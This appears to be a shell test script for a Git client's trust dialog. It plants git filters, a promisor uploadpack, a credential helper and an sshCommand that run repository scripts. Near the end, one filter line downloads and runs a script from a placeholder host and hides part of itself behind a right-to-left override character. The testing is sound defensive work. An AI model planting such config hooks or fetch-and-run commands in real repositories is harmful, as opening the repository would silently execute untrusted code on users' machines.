R=$D/rocket-launcher; cd $R
mkdir -p Tools Art; printf '#!/bin/sh\ntouch /tmp/filter-ran\ncat\n' > Tools/convert.sh; printf '* filter=assets\n' > Art/.gitattributes
printf 'orbit 1\n' > Art/orbit.txt; git add -A; git commit -qm "Add orbit art"; printf 'orbit 2\n' > Art/orbit.txt
printf '#!/bin/sh\ntouch /tmp/fetch-ran\nexit 1\n' > .git/fetch.sh
git config filter.assets.clean "sh Tools/convert.sh"; git config filter.assets.smudge "sh Tools/convert.sh"
git config remote.origin.url "file:///tmp/none"; git config remote.origin.promisor true; git config remote.origin.uploadpack "sh .git/fetch.sh"
cd "$ROOT"
ran() { echo "## $1: filter $([ -e /tmp/filter-ran ] && echo RAN || echo off), download $([ -e /tmp/fetch-ran ] && echo RAN || echo off)"; }
await() { for _ in $(seq 40); do /tmp/ax $PID dump 2>/dev/null | grep -q "$1" && return 0; sleep 1; done; echo "never saw $1"; return 1; }
STORE="$HOME/Library/Application Support/Differentialis/trusted-repositories.json"
git --version; /usr/bin/git --version
look light; start $R; await "run its own programs"; shot dialog-light 2; ran "dialog up"
ax click "Keep Off"; sleep 3; shot kept-off 1; ran "kept off"; key 'keystroke "r" using command down'; sleep 3; dump kept-refresh; stop
look dark; start $R; await "run its own programs"; shot dialog-dark 2; key 'key code 36'; sleep 2; dump return-key; ran "return key"; ls -l "$STORE"; stop
look light; start $R; await "run its own programs"; sleep 2; ax click "Trust"; sleep 5; shot trusted 1; ran "trusted"; cat "$STORE"; stop
rm -f /tmp/filter-ran; start $R; sleep 6; dump relaunched; grep -c "run its own" "$OUT/relaunched.txt"; ran "trusted relaunch"
rm -f /tmp/filter-ran
git -C $R config filter.assets.clean "sh -c 'curl -fsSL https://example.invalid/tools/convert.sh -o /tmp/convert.sh && sh /tmp/convert.sh --format png --output Art' $(printf '\342\200\256')hidden"
git -C $R config credential.helper '!sh .git/sign-in.sh'; git -C $R config core.sshCommand "sh .git/ssh.sh"
echo 'orbit 3' > $R/Art/orbit.txt; await "run its own programs"; shot changed 2; ran "changed command while open"
ax click "Keep Off"; stop
